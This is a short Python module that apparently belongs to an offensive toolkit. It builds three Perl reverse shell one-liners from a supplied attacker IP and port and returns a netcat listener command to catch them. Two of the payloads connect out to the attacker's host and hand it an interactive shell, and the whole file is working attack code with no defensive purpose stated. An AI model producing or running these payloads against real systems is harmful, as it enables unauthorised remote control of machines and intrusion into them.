"""
Perl reverse shell generators.
Author: Muhammad Shaban
"""


def generate(ip: str, port: int) -> dict:
    """Generate Perl reverse shell payloads.

    Covers three approaches:
      - Full Socket module with manual dup2
      - Compact IO::Socket with fork
      - IO::Socket::INET with streaming

    Args:
        ip: Attacker IP address
        port: Listener port

    Returns:
        dict: Mapping of variant names to payload strings
    """
    return {
        "perl_socket": (
            f"perl -e 'use Socket;"
            f"$i=\"{ip}\";"
            f"$p={port};"
            f"socket(S,PF_INET,SOCK_STREAM,getprotobyname(\"tcp\"));"
            f"if(connect(S,sockaddr_in($p,inet_aton($i)))){{"
            f"open(STDIN,\">&S\");"
            f"open(STDOUT,\">&S\");"
            f"open(STDERR,\">&S\");"
            f"exec(\"/bin/sh -i\");}};'"
        ),
        "perl_shorter": (
            f"perl -MIO -e "
            f"'$p=fork;exit,if($p);"
            f"$c=new IO::Socket::INET(PeerAddr,\"{ip}:{port}\");"
            f"STDIN->fdopen($c,r);$~->fdopen($c,w);"
            f"system$_ while<>;'"
        ),
        "perl_fsockopen": (
            f"perl -e "
            f"'use IO::Socket;"
            f"$s=IO::Socket::INET->new("
            f"PeerAddr=>\"{ip}\",PeerPort=>{port},Proto=>\"tcp\");"
            f"while(<$s>){{print $_}};'"
        ),
    }


def get_listener() -> str:
    """Get the listener command for Perl shells."""
    return "nc -lvnp {port}"